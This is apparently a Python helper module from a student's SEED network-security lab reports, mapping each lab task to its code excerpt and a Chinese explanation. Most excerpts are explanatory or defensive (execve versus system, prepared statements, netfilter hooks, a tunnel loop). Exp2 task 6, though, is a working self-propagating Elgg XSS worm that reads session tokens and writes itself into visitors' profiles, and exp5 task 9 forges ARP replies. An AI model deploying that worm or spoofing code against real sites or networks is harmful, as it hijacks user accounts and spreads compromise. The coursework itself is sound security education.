# -*- coding: utf-8 -*-
"""
netsec_code.py —— 报告里要列出的「关键代码段」
================================================

SEED 各实验手册末尾的「提交」章节要求：列出重要的代码段并附上解释，
只贴代码不加解释不给分。这里按实验整理代码片段（均为本人在实验中实际
使用的源码，原始文件在 script/netsec_sources/ 或虚拟机 ~/161/expN 下），
由各 build_netsec_*.py 在生成报告时挂到对应任务上。

结构：CODE[实验代号][任务标题子串] = 代码行列表
"""

CODE = {
    "exp1": {
        "Task 8": [
            "/* catall.c：用 system() 调用 /bin/cat 的 Set-UID 程序 */",
            'v[0] = "/bin/cat"; v[1] = argv[1]; v[2] = NULL;',
            "command = malloc(strlen(v[0]) + strlen(v[1]) + 2);",
            'sprintf(command, "%s %s", v[0], v[1]);',
            "system(command);            // 交给 shell 解析，; 会被当成命令分隔符",
            "",
            "/* catall_exec.c：只把上面这一行换成 execve()，其余不变 */",
            "// system(command);",
            "execve(v[0], v, NULL);      // 不经过 shell，整个文件名当成一个参数",
        ],
        "Task 9": [
            'fd = open("/etc/zzz", O_RDWR | O_APPEND);   // 以 root 权限打开',
            'if (fd == -1) { printf("Cannot open /etc/zzz\\n"); exit(0); }',
            'printf("fd is %d\\n", fd);',
            "setuid(getuid());                           // 主动永久放弃特权",
            'v[0] = "/bin/sh"; v[1] = 0;',
            "execve(v[0], v, 0);                         // 起一个普通 shell",
        ],
    },
    "exp2": {
        "任务 6": [
            'HACKED-BY-161<script id="worm161">',
            "setTimeout(function(){",
            '  var s = document.getElementById("worm161"); if (!s) return;',
            "  var ts = elgg.security.token.__elgg_ts;",
            "  var tk = elgg.security.token.__elgg_token;",
            "  var me = elgg.session.user.guid;",
            '  var code = "HACKED-BY-161" + s.outerHTML;    // 复制自身代码',
            "  var f = new XMLHttpRequest();",
            '  f.open("POST","http://www.seed-server.com/action/friends/add",true);',
            '  f.setRequestHeader("Content-Type","application/x-www-form-urlencoded");',
            '  f.send("friend=59&__elgg_ts="+ts+"&__elgg_token="+tk);  // 加 samy 为好友',
            '  var b = "__elgg_ts="+ts+"&__elgg_token="+tk+"&guid="+me+',
            '          "&description="+encodeURIComponent(code)+"&accesslevel%5Bdescription%5D=2";',
            "  var p = new XMLHttpRequest();",
            '  p.open("POST","http://www.seed-server.com/action/profile/edit",true);',
            '  p.setRequestHeader("Content-Type","application/x-www-form-urlencoded");',
            "  p.send(b);                                   // 把代码写进访客的资料",
            "}, 2000);",
            "</script>",
        ],
    },
    "exp3": {
        "任务 4": [
            "/* 改写前（unsafe_home.php）：字符串拼接，输入被当成 SQL 代码 */",
            '  $sql = "SELECT id, name, eid, salary, birth, ssn, phoneNumber, address,"',
            '       . " email, nickname, Password FROM credential"',
            '       . " WHERE name= \'$input_uname\' and Password=\'$hashed_pwd\'";',
            "  $result = $conn->query($sql);",
            "",
            "/* 改写后：prepared statement，输入只作为参数绑定 */",
            '  $sql = "SELECT id, name, eid, salary, birth, ssn, phoneNumber, address,"',
            '       . " email, nickname, Password FROM credential WHERE name= ? and Password= ?";',
            "  $stmt = $conn->prepare($sql);",
            '  $stmt->bind_param("ss", $input_uname, $hashed_pwd);',
            "  $stmt->execute();",
            "  $result = $stmt->get_result();",
        ],
    },
    "exp4": {
        "任务 1.B": [
            "static unsigned int printInfo(void *priv, struct sk_buff *skb,",
            "                              const struct nf_hook_state *state)",
            "{",
            "  struct iphdr *iph = ip_hdr(skb);",
            "  switch (state->hook) {",
            '    case NF_INET_LOCAL_IN:     hook = "LOCAL_IN";     break;',
            '    case NF_INET_LOCAL_OUT:    hook = "LOCAL_OUT";    break;',
            '    case NF_INET_PRE_ROUTING:  hook = "PRE_ROUTING";  break;',
            '    case NF_INET_POST_ROUTING: hook = "POST_ROUTING"; break;',
            '    case NF_INET_FORWARD:      hook = "FORWARD";      break;',
            "  }",
            '  printk(KERN_INFO "*** %s: %pI4 --> %pI4 (%s)\\n",',
            "         hook, &iph->saddr, &iph->daddr, proto);",
            "  return NF_ACCEPT;              // 只打印，不改变包的去向",
            "}",
            "",
            "static unsigned int blockPing(void *priv, struct sk_buff *skb,",
            "                              const struct nf_hook_state *state)",
            "{",
            "  if (icmp_echo_request) {",
            '    printk(KERN_WARNING "*** Dropping ICMP echo-request from %pI4\\n", ...);',
            "    return NF_DROP;              // 丢包",
            "  }",
            "  return NF_ACCEPT;",
            "}",
        ],
    },
    "exp5": {
        "任务 3": [
            "tun, ifname = create_tun(args.tun_name)     # ioctl(TUNSETIFF)",
            'os.system("ip addr add %s dev %s" % (args.tun_ip, ifname))',
            'os.system("ip link set dev %s up" % ifname)',
            "for r in args.route:",
            '    os.system("ip route add %s dev %s" % (r, ifname))',
            "",
            "while True:",
            "  r, _, _ = select.select([tun, sock], [], [])",
            "  if tun in r:                  # 从 TUN 读到内层 IP 包",
            "    pkt = os.read(tun, 2048)",
            "    sock.sendto(pkt, peer)      # 封装进 UDP 发往对端",
            "  if sock in r:                 # 从 UDP 收到封装包",
            "    pkt, addr = sock.recvfrom(2048)",
            "    os.write(tun, pkt)          # 解封装，交回内核协议栈",
        ],
        "任务 9": [
            'ifr = struct.pack("16sH", b"tap%d", IFF_TAP | IFF_NO_PI)  # TAP 而非 TUN',
            "ifname = fcntl.ioctl(tap, TUNSETIFF, ifr).decode()[:16].strip('\\x00')",
            "",
            "ether = Ether(pkt)              # 读到的是完整以太网帧，含 MAC 头",
            "print(ether.summary())          # Ether / ARP who has 1.2.3.4 says 192.168.53.1",
            "",
            "if fake and ARP in ether and ether[ARP].op == 1:     # 是 ARP 请求",
            '    newpkt = (Ether(dst=ether.src, src="aa:bb:cc:dd:ee:ff") /',
            '              ARP(psrc=arp.pdst, hwsrc="aa:bb:cc:dd:ee:ff",',
            "                  pdst=arp.psrc, hwdst=ether.src, op=2))",
            "    os.write(tap, bytes(newpkt))  # 伪造 ARP 应答写回接口",
        ],
    },
}


def attach(lab_key, tasks):
    """把某实验的代码段挂到对应任务上（按标题子串匹配）。"""
    table = CODE.get(lab_key, {})
    for t in tasks:
        for key, lines in table.items():
            if key in t.get("title", ""):
                t["code"] = lines
                n = note_for(lab_key, t["title"])
                if n:
                    t["code_note"] = n
                break
    return tasks

# 每段代码配的说明（SEED 手册要求「列出代码并解释」，只贴代码不得分）
NOTE = {
    "exp1": {
        "Task 8": "对照这两行就能看出差别：system() 把拼好的字符串交给 shell 重新解析，"
                  "文件名里的“;”被当成命令分隔符，于是 rm 被执行；execve() 直接以参数数组启动 /bin/cat，"
                  "整个字符串只是一个文件名，注入失效。这也是 Set-UID 程序禁用 system() 的原因。",
        "Task 9": "open() 是在特权态执行的，返回的 fd 已绑定到 root 属主的 /etc/zzz；"
                  "setuid(getuid()) 只改变进程的后续权限，不会收回已打开的描述符。"
                  "因此新起的 shell 仍能用 >&3 写入该文件，这就是能力泄漏。",
    },
    "exp2": {
        "任务 6": "要点有三：① setTimeout 必须等页面把 elgg 对象初始化完，否则取不到 token；"
                  "② 令牌从受害者自己的页面读取，所以请求对服务器而言是“合法”的；"
                  "③ 用 s.outerHTML 复制自身写回访客资料，从而实现链式传播。",
    },
    "exp3": {
        "任务 4": "prepare() 先把带 ? 的语句编译好，bind_param() 只把用户输入当作字符串值填入，"
                  "不会再被解析成 SQL 语法，所以 Admin'# 之类 payload 只会被当成“不存在的用户名”。",
    },
    "exp4": {
        "任务 1.B": "printInfo 注册在五个钩子上，仅打印五元组并返回 NF_ACCEPT，用来观察路径；"
                    "blockPing 命中 ICMP echo-request 时返回 NF_DROP 直接丢包。"
                    "返回值决定内核是否继续传递该包，这是 netfilter 模块式防火墙的关键。",
    },
    "exp5": {
        "任务 3": "select 同时等待 TUN 与 UDP 套接字：从 TUN 读到的内层 IP 包原样作为 UDP 载荷发出，"
                  "收到的 UDP 载荷再写回 TUN。配合 ip route add 把内网网段指向该接口，"
                  "内核才会把这些包交给本程序，这正是 IP-in-UDP 隧道的核心。",
        "任务 9": "把接口类型从 IFF_TUN 换成 IFF_TAP 后，读到的是带 MAC 头的完整以太网帧；"
                  "程序判断出 ARP 请求后构造 op=2 的应答写回接口，"
                  "于是 arping 一个不存在的地址也能收到应答，这就是 ARP 欺骗的原型。",
    },
}


def note_for(lab_key, task_title):
    for key, text in NOTE.get(lab_key, {}).items():
        if key in task_title:
            return text
    return None